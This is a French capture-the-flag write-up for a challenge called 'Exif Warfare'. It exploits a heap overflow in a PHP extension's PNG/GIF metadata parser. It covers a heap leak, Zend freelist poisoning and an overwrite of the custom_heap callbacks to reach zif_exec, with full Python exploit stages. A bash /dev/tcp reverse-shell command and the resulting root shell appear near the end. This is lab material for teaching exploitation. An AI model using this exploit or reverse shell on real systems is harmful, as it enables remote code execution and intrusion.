# Exif Warfare — Write-up

> **TL;DR** — Heap overflow dans une extension PHP : le `memcpy` d'une métadonnée déborde sur le slot voisin de la page heap. On s'en sert pour empoisonner la freelist de Zend et faire renvoyer par `emalloc` un pointeur arbitraire. On overwrite ainsi les callbacks `custom_heap` (`_malloc/_free/_realloc`), on active `use_custom_heap = 1`, et le prochain `efree` appelle `zif_exec` avec un `zend_execute_data` qu'on contrôle → RCE.

L'idée du challenge consiste à comprendre le fonctionnement du heap d'une extension PHP (Zend).

Zend gère son heap indépendamment de la libc. Pourquoi ?

La raison est que Zend fait beaucoup de petites allocations. Pour rendre cela performant, Zend fait une première demande à la libc (mmap) pour obtenir de la mémoire.

Cette première allocation récupère 2 Mo d'un coup. PHP divise ensuite ces 2 Mo en 512 pages de 4 Ko.
https://github.com/php/php-src/blob/PHP-8.2.12/Zend/zend_alloc.c#L499


Sachant cela, Zend stocke le heap dans la première page de 4 Ko.
https://github.com/php/php-src/blob/PHP-8.2.12/Zend/zend_alloc.c#L1900

En regardant plus en détail à quoi ressemble la structure du heap :
https://github.com/php/php-src/blob/PHP-8.2.12/Zend/zend_alloc.c#L234

Ce qui nous intéresse pour ce challenge réside en partie dans cette structure :
```c++
int                use_custom_heap;
/*....skip...*/
zend_mm_free_slot *free_slot[ZEND_MM_BINS]; /* free lists for small sizes */
/*....skip...*/
union {
  struct {
    void      *(*_malloc)(size_t);
    void       (*_free)(void*);
    void      *(*_realloc)(void*, size_t);
  } std;
  struct {
    void      *(*_malloc)(size_t ZEND_FILE_LINE_DC ZEND_FILE_LINE_ORIG_DC);
    void       (*_free)(void*  ZEND_FILE_LINE_DC ZEND_FILE_LINE_ORIG_DC);
    void      *(*_realloc)(void*, size_t  ZEND_FILE_LINE_DC ZEND_FILE_LINE_ORIG_DC);
  } debug;
} custom_heap;
```


Avant toute chose, il est important de comprendre les [ZEND_MM_BINS]
https://github.com/php/php-src/blob/PHP-8.2.12/Zend/zend_alloc_sizes.h#L32


En l'occurrence, en décompilant l'extension .so, on se rend compte que les `ecalloc(1, 0x1c0)` tombent dans le bin numéro 18, soit 448 bytes. C'est-à-dire qu'il y a 9 slots de 448 bytes dans une page de 4 Ko.


## Compréhension du programme


Tout d'abord, examinons le fichier challenge.php. On constate que notre programme nous donne un leak correspondant à l'adresse de php_base (cela nous sera utile pour la fin de notre exploitation).

```c
00402359    zval* zif_get_leak(zend_execute_data* execute_data, zval* return_value)

00402359    {
00402359        zend_execute_data* execute_data_1 = execute_data;
00402386        FILE* rax = fopen("/proc/self/maps", &data_404014);
0040238f        uintptr_t base = 0;
00402412        char line[0x100];
00402412        
00402412        while (fgets(&line, 0x100, rax))
00402412        {
00402412            if (strstr(&line, &data_404026, &data_404026)
00402412                && strstr(&line, "r--p", "r--p"))
004023b8            {
004023f8                __isoc99_sscanf(&line, &data_40402f, &base, &data_40402f);
004023fd                break;
004023b8            }
00402412        }
00402412        
00402423        fclose(rax);
00402441        *(uint64_t*)((char*)&return_value->value + 0) = base;
00402448        *(uint32_t*)((char*)&return_value->u1 + 0) = 4;
00402451        return return_value;
00402359    }
```


On comprend que notre programme accepte uniquement des images ayant une extension png ou gif.


En se penchant d'abord sur le traitement d'un .png :
```php
$result = read_png_metadata($data);
```

Passons à la compréhension du programme via la décompilation. On tombe sur cette fonction intéressante :

```C
0040306e    int png_extract_metadata(png_textp text_ptr, int num_text, struct metadata_t* metadata)

0040306e    {
0040306e        int i;
0040306e        
0040332d        for (i = 0; i < num_text; i += 1)
0040332d        {
0040332d            int32_t rax_9 = strcmp(text_ptr[(int64_t)i].key, "Author", "Author");
004030c3            int64_t i_1;
004030c3            
004030c3            if (!rax_9)
004030cc                i_1 = (int64_t)i;
004030cc            
004030f1            if (rax_9 || text_ptr[i_1].text_length > 0x1c0)
004030f1            {
0040316d                int32_t rax_44 = strcmp(text_ptr[(int64_t)i].key, "Date", "Date");
004031a0                int64_t i_2;
004031a0                
004031a0                if (!rax_44)
004031a9                    i_2 = (int64_t)i;
004031a9                
004031ce                if (rax_44 || text_ptr[i_2].text_length > 0x1c0)
004031ce                {
0040327f                    if (!strcmp(text_ptr[(int64_t)i].key, "Description", "Description")
0040327f                        && text_ptr[(int64_t)i].text_length <= 0x1c0)
0040327f                    {
004032c5                        metadata->description = _ecalloc(1, 448);
0040331e                        memcpy(metadata->description, text_ptr[(int64_t)i].text, 
0040331e                            text_ptr[(int64_t)i].text_length);
0040327f                    }
004031ce                }
004031ce                else
004031ce                {
004031e6                    metadata->date = _ecalloc(1, 0x1c0);
0040323f                    memcpy(metadata->date, text_ptr[(int64_t)i].text, 
0040323f                        text_ptr[(int64_t)i].text_length);
004031ce                }
004030f1            }
004030f1            else
004030f1            {
00403109                metadata->author = _ecalloc(1, 0x1c0);
00403160                memcpy(metadata->author, text_ptr[(int64_t)i].text, 
00403160                    text_ptr[(int64_t)i].text_length);
004030f1            }
0040332d        }
0040332d        
00403336        return i;
0040306e    }
```

Le memcpy dans cette fonction est interpellant : il copie la chaîne de caractères d'une métadonnée de l'image (d'une taille de 448 bytes) sans placer de null byte à la fin.

À la suite de png_extract_metadata(), nous avons la fonction png_return_metadata qui nous permet de retourner les chaînes extraites des métadonnées :
```C
00403365    char* png_return_metadata(struct metadata_t* metadata, zval* return_value)

00403365    {
00403365        *(uint64_t*)((char*)&return_value->value + 0) = _zend_new_array_0();
00403395        *(uint32_t*)((char*)&return_value->u1 + 0) = 0x307;
00403395        
004033a6        if (metadata->author)
004033a6        {
004033e0            add_assoc_string_ex(return_value, "Author", 6, metadata->author);
004033f0            _efree(metadata->author);
004033a6        }
004033a6        
00403400        if (metadata->date)
00403400        {
0040343b            add_assoc_string_ex(return_value, "Date", 4, metadata->date);
0040344c            _efree(metadata->date);
00403400        }
00403400        
00403455        char* description = metadata->description;
00403455        
0040345c        if (!description)
004034af            return description;
004034af        
00403497        add_assoc_string_ex(return_value, "Description", 0xb, metadata->description);
004034a8        return _efree(metadata->description);
00403365    }
```

Ce qui est intéressant, c'est le add_assoc_string_ex() : il permet d'associer une chaîne à la valeur de retour renvoyée vers notre .php. Je laisse les plus curieux aller voir le code source. Mais on peut facilement supposer, puisqu'aucun argument de taille de notre chaîne metadata n'est passé, que cette fonction lit jusqu'à trouver un `\0`.


Donc le combo des fonctions png_extract_metadata + png_return_metadata nous permet de leak un pointeur vers une page de 448 bytes du heap.

```python
def stage_0():
    PNG_SIGNATURE = b"\x89PNG\r\n\x1a\n"
    
    width, height = 1, 1
    ihdr_data = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    ihdr = chunk(b"IHDR", ihdr_data)
    raw_data = b"\x00" + b"\xff\x00\x00"
    idat = chunk(b"IDAT", zlib.compress(raw_data))
    iend = chunk(b"IEND", b"")
    author = text_chunk(b"Author", b"A" * 448)
    png = PNG_SIGNATURE + ihdr + author + idat + iend
    
    s.send(struct.pack('<I', len(png)) + png)
    
    s.recvuntil(b'author: ')
    date_raw = s.recvuntil(b'\n')[:-1]
    leaked_heap = struct.unpack('<Q', date_raw[448:454] + b'\x00\x00')[0]
    return leaked_heap
```

Notre première étape consiste donc à remplir notre metadata author de 448 bytes afin que `add_assoc_string_ex` lise le pointeur du prochain ecalloc(), qui dans notre cas correspond à celui de description (si nous avons fourni une métadonnée).

Voici notre pointeur leaké : `Leaked heap address: 0x7ffff4492380`.
Grâce à ce pointeur, nous pouvons retrouver la première page dans laquelle est contenu notre heap grâce à ceci :
https://github.com/php/php-src/blob/PHP-8.2.12/Zend/zend_alloc.c#L155
```C
#define ZEND_MM_ALIGNED_BASE(size, alignment) \
	(((size_t)(size)) & ~((alignment) - 1))
```

Voici la fonction python :
```python
def calc_heap(heap_leak):
    offset = heap_leak & (0x200000 - 1)
    return heap_leak - offset
hex(calc_heap(0x7ffff4492380))

>>> 0x7ffff4400000
```


Avec ceci, via GDB, nous pouvons retrouver notre structure en castant ce pointeur en `zend_mm_chunk` :

```C
pwndbg> p *(zend_mm_chunk*) 0x7ffff4400000
$1 = {
  heap = 0x7ffff4400040,
  next = 0x7ffff4400000,
  prev = 0x7ffff4400000,
  free_pages = 369,
  free_tail = 150,
  num = 0,
  reserve = '\000' <repeats 27 times>,
  heap_slot = {
    use_custom_heap = 0,
    storage = 0x0,
    size = 405112,
    peak = 436040,
    free_slot = {0x7ffff4401020, 0x7ffff445f050, 0x7ffff4403078, 0x7ffff44572e0, 0x7ffff446a528, 0x7ffff44022a0, 0x7ffff4458188, 0x7ffff448a000, 0x7ffff44750a0, 0x7ffff447b0c0, 0x7ffff4456230, 0x7ffff4489000, 0x7ffff445e280,
      0x7ffff447d180, 0x7ffff447c2a0, 0x7ffff448b100, 0x7ffff446b280, 0x0, 0x0, 0x7ffff4490200, 0x7ffff4470280, 0x7ffff4493000, 0x0, 0x0, 0x7ffff4476500, 0x7ffff447e600, 0x0, 0x7ffff448c000, 0x7ffff4459a00, 0x0},
    real_size = 2097152,
    real_peak = 2097152,
    limit = 134217728,
    overflow = 0,
    huge_list = 0x0,
    main_chunk = 0x7ffff4400000,
  /*.......skip.......*/
    custom_heap = {
      std = {
        _malloc = 0x0,
        _free = 0x0,
        _realloc = 0x0
      },
      debug = {
        _malloc = 0x0,
        _free = 0x0,
        _realloc = 0x0
      }
    },
    tracked_allocs = 0x0
  },
  free_map = {18446744073709551615, 18446744073709551615, 3931655, 0, 0, 0, 0, 0},
}
```




À partir de maintenant, nous allons passer aux images .gif.

```C
004026a7    zend_bool read_gif_metadata_from_data(char* data, size_t data_len, 
004026a7      zval* return_value)

004026a7    {
004026a7        if (gif_read_sig(data) != 1)
004026d2        {
004026fc            php_error_docref(0, 2, "Not a valid GIF file");
004026f2            return 0;
004026d2        }
004026d2        
004026fc        zend_array* rax_5;
004026fc        int512_t zmm0_1;
004026fc        rax_5 = _zend_new_array_0();
00402718        *(uint64_t*)((char*)&return_value->value + 0) = rax_5;
0040271f        *(uint32_t*)((char*)&return_value->u1 + 0) = 0x307;
00402726        (uint128_t)zmm0_1 = {0};
0040272a        struct metadata_t metadata;
0040272a        metadata.author = 0;
0040272a        metadata.author_len = 0;
0040272e        metadata.date = 0;
0040272e        metadata.date_len = 0;
00402732        metadata.description = 0;
00402732        metadata.description_len = 0;
0040274d        void* rax_10 = memmem(data, data_len, "Author:", 7, zmm0_1);
0040274d        
0040275b        if (rax_10)
0040275b        {
0040276d            void* rax_13 = &data[data_len] - ((char*)rax_10 + 7);
00402785            char* rax_15 = memchr((char*)rax_10 + 7, 0xa, rax_13);
00402793            void* rax_17;
00402793            
00402793            rax_17 = !rax_15 ? rax_13 : rax_15 - ((char*)rax_10 + 7);
00402793            
004027ac            metadata.author = _emalloc_448();
004027c2            memcpy(metadata.author, (char*)rax_10 + 7, rax_17);
0040275b        }
0040275b        
004027de        void* rax_21 = memmem(data, data_len, "Date:", 5);
004027de        
004027ec        if (rax_21)
004027ec        {
004027fe            void* rax_24 = &data[data_len] - ((char*)rax_21 + 5);
00402816            char* rax_26 = memchr((char*)rax_21 + 5, 0xa, rax_24);
00402824            void* rax_28;
00402824            
00402824            rax_28 = !rax_26 ? rax_24 : rax_26 - ((char*)rax_21 + 5);
00402824            
0040283d            metadata.date = _emalloc_448();
00402853            memcpy(metadata.date, (char*)rax_21 + 5, rax_28);
004027ec        }
004027ec        
0040286f        void* rax_32 = memmem(data, data_len, "Description:", 0xc);
0040286f        
0040287d        if (rax_32)
0040287d        {
0040288f            void* rax_35 = &data[data_len] - ((char*)rax_32 + 0xc);
004028a7            char* rax_37 = memchr((char*)rax_32 + 0xc, 0xa, rax_35);
004028b5            void* rax_39;
004028b5            
004028b5            rax_39 = !rax_37 ? rax_35 : rax_37 - ((char*)rax_32 + 0xc);
004028b5            
004028ce            metadata.description = _emalloc_448();
004028e4            memcpy(metadata.description, (char*)rax_32 + 0xc, rax_39);
0040287d        }
0040287d        
004028f0        _efree(metadata.date);
004028fc        _efree(metadata.author);
00402901        return 1;
004026a7    }
```

Ici aussi, nous constatons qu'on fait un emalloc de taille 448 bytes ; néanmoins, le memcpy prend la longueur de la chaîne contenue dans notre metadata. Cette longueur est déterminée en lisant jusqu'à trouver un `\0`.


Donc l'idée est d'overflow le metadata `author` avec 447 bytes suivis d'un pointeur vers l'endroit que l'on veut overwrite. C'est-à-dire que lorsque emalloc sera appelé pour le metadata `date`, il prendra notre pointeur, qui sera utilisé lors du prochain emalloc par `description`.

Les slots de 448 bytes étant contigus dans la page, déborder `author` écrit sur le début du slot voisin, là où Zend stocke le pointeur « next » de la freelist :

```
Page de 4 Ko (0x...000)
+------------------------------------+----------------+-------- ...
| slot author (448)                  | slot date (448)|
|                                    |                |
+------------------------------------+----------------+-------- ...
|<-------- 447 bytes "AAAA" -------->|<- ptr écrit -->|
                                     freelist->next = notre pointeur
```

Au prochain `emalloc(448)`, Zend dépile la freelist et renvoie donc l'adresse qu'on a écrite — ici on vise le header du chunk (offset `0x40`) pour atteindre `custom_heap`.

Dans le stage_0, nous allons overwrite les fonctions `_malloc, _free, _realloc` contenues dans `custom_heap->std` afin que, par la suite, ces fonctions soient utilisées.

D'où l'utilité du leak de php_base donné au début : il nous permet de réassigner les valeurs de `emalloc, erealloc` avec un padding afin de ne pas avoir une boucle infinie :

```C
pwndbg> disas _emalloc
0x0000555555935a40 <+0>:	mov    rax,QWORD PTR [rip+0xeeafe9]        # 0x555556820a30 <alloc_globals>
0x0000555555935a47 <+7>:	mov    edx,DWORD PTR [rax]
0x0000555555935a49 <+9>:	test   edx,edx
0x0000555555935a4b <+11>:	jne    0x55555562650f <_emalloc.cold>
/*......skip.......*/
0x000055555562650f <-3208497>:	jmp    0x55555562606c <_malloc_custom>
```

Enfin, nous utilisons la fonction zif_exec, qui nous permet d'exécuter une commande pour notre futur reverse shell. https://github.com/php/php-src/blob/PHP-8.2.12/ext/standard/exec.c#L114
```python
def stage_1(s, leaked_addr: int, php_base: int):
  author = b'A' * 447 + p64(calc_heap(leaked_addr) + OFFSET_CUSTOM_EMALLOC)  # overflow
  date   = b'B' * 440
  desc   = p64(php_base + OFFSET_EMALLOC) + p64(php_base + OFFSET_ZIF_EXEC) + p64(php_base + OFFSET_EREALLOC)

  raw_stage_1 = make_gif([
      (b'Author:',      author),
      (b'Date:',        date),
      (b'Description:', desc),
  ])
  
  s.send(raw_stage_1)
```

Après ce premier stage, voici à quoi ressemble notre heap :
```C
/*......skip.....*/
custom_heap = {
  std = {
    _malloc = 0x55555562650f <_emalloc.cold>,
    _free = 0x555555875a60 <zif_exec>,
    _realloc = 0x55555562651f <_erealloc.cold>
  },
  /*.....skip.....*/
}
```


Maintenant, afin que l'extension utilise ces fonctions custom, nous devons mettre le champ `use_custom` à 1, en utilisant le même principe que dans le stage 0 : un overflow dans la métadonnée `author` pour une écriture arbitraire.


De plus, après avoir analysé ce que fait la fonction zif_exec, on se rend compte qu'elle prend une structure `zend_execute_data`. Nous devons donc crafter celle-ci afin que notre custom _free reçoive cette structure, que nous avons forgée dans les métadonnées de date et author.


 ```C
 struct _zend_execute_data {
	const zend_op       *opline;           /* executed opline                */
	zend_execute_data   *call;             /* current call                   */
	zval                *return_value;
	zend_function       *func;             /* executed function              */
	zval                 This;             /* this + call_info + num_args    */
	zend_execute_data   *prev_execute_data;
	zend_array          *symbol_table;
	void               **run_time_cache;   /* cache op_array->run_time_cache */
	zend_array          *extra_named_params;
};

struct _zval_struct {
    zend_value  value;       // +0x00 du zval (= +0x50 dans exe)  — 8 octets
    union { uint32_t type_info; ... } u1;   // +0x08 du zval (= +0x58)
    union { ... } u2;        // +0x0c du zval (= +0x5c)
};

typedef union _zend_value {
    zend_long      lval;
    zend_string   *str;      // ← quand type == IS_STRING, value EST ce pointeur
    zend_array    *arr;
    zend_object   *obj;
    ...
} zend_value;

struct _zend_string {
	zend_refcounted_h gc;
	zend_ulong        h;     /* hash value */
	size_t            len;
	char              val[1];
};

typedef struct _zend_refcounted_h {
	uint32_t         refcount;   /* reference counter 32-bit */
	union {
		uint32_t type_info;
	} u;
} zend_refcounted_h;
```



Voici donc le stage_2 :

```python
def stage_2(s, leaked_heap: int):
    # Author: fake zend_string
    author  = p32(1) + p32(0)                       # gc.refcount=1, gc.type_info=0
    author += p64(0)                                # hash
    author += p64(len(CMD))                         # len
    author += CMD + b'\x00'                         # val[]
    author += b'\x00' * (447 - len(author))         # pad to byte 448
    author += p64(calc_heap(leaked_heap) + 0x40)         

    # Date: execute_data (80 bytes) + ARG1 (16 bytes) = 96 bytes
    exe  = b'\x00' * 0x18                           # +0x00 opline*, call*, return_value*
    exe += p64(0)                                   # +0x18 func*
    exe += b'\x00' * 0x08                           # +0x20 This.value
    exe += p32(0)                                   # +0x28 This.u1.type_info
    exe += p32(1)                                   # +0x2c num_args = 1
    exe += b'\x00' * 0x20                           # +0x30 prev*, symtab*, rtcache*, extra*
    
    # ARG1 zval at +0x50 (execute_data + sizeof(zend_execute_data))
    exe += p64(leaked_heap - 0x380)                 # +0x50 value.str → fake zend_string in author
    exe += p32(6)                                   # +0x58 IS_STRING
    exe += p32(0)                                   # +0x5c u2
    exe += b'\x00' * (448 - len(exe))               # pad to byte 448
    
    desc  = p32(1) + b'\x00' * 76                   # use_custom_heap=1, rest zeros

    raw_stage_2 = make_gif([
        (b'Author:',      author),
        (b'Date:',        exe),
        (b'Description:', desc),
    ])
    
    s.send(raw_stage_2)

CMD = b'bash -c "setsid bash -i >& /dev/tcp/172.17.0.1/4444 0>&1 &"'
```

https://man7.org/linux/man-pages/man2/setsid.2.html


```bash
[yoda@iam ~] $ nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 172.17.0.2 45466
bash: cannot set terminal process group (-1): Inappropriate ioctl for device
bash: no job control in this shell
root@a3d3bffc90ba:/app# cat flag.txt
fake-flag
root@a3d3bffc90ba:/app#
```


